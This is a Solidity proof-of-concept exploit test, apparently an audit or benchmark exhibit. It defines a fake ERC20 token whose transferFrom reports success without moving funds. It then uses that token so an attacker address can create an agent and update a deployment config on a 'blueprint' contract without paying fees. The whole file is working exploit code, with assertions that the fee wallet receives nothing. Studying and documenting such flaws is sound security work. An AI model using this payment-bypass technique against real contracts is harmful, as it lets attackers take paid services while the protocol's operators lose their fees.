// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

// Non-compliant token: transferFrom returns true without moving any funds.
// SafeERC20 only checks the boolean return value, so the payment gate is
// bypassed and the fee wallet receives nothing.
contract LyingToken_9015_L10b3_r4 {
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

contract Exploit_9015_L10b3_r4 is ExhibitHarness {
    function exploit() internal override {
        LyingToken_9015_L10b3_r4 token = new LyingToken_9015_L10b3_r4();
        address tokenAddr = address(token);
        uint256 largeCost = 100e18;

        // Owner configures the lying token with a large create/update cost
        blueprint.addPaymentAddress(tokenAddr);
        blueprint.setCreateAgentTokenCost(tokenAddr, largeCost);
        blueprint.setUpdateCreateAgentTokenCost(tokenAddr, largeCost);

        address attacker = address(0xBEEF);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
        _measureToken(tokenAddr);
        _impact("token_decimals", 18);
        _impact("amount", largeCost);
        _impact("broken_invariant", 1);
        _impact("cond_noncompliant_token", 1);

        // Step 1: create agent with lying token (bypasses payment)
        bytes32 projectId = keccak256("max-cost-bypass");
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "url", tokenAddr
        );
        assertTrue(requestID != bytes32(0), "agent creation should succeed without payment");
        assertEq(blueprint.getLatestDeploymentRequestID(attacker), requestID, "request not recorded");
        assertEq(token.balanceOf(feeWallet), 0, "fee wallet should not receive tokens");
        assertEq(token.balanceOf(attacker), 0, "attacker should not pay");

        // Step 2: sibling function - updateWorkerDeploymentConfig also bypasses payment
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(tokenAddr, projectId, requestID, "updated-config");
        assertEq(token.balanceOf(feeWallet), 0, "fee wallet should still not receive tokens");
    }
}
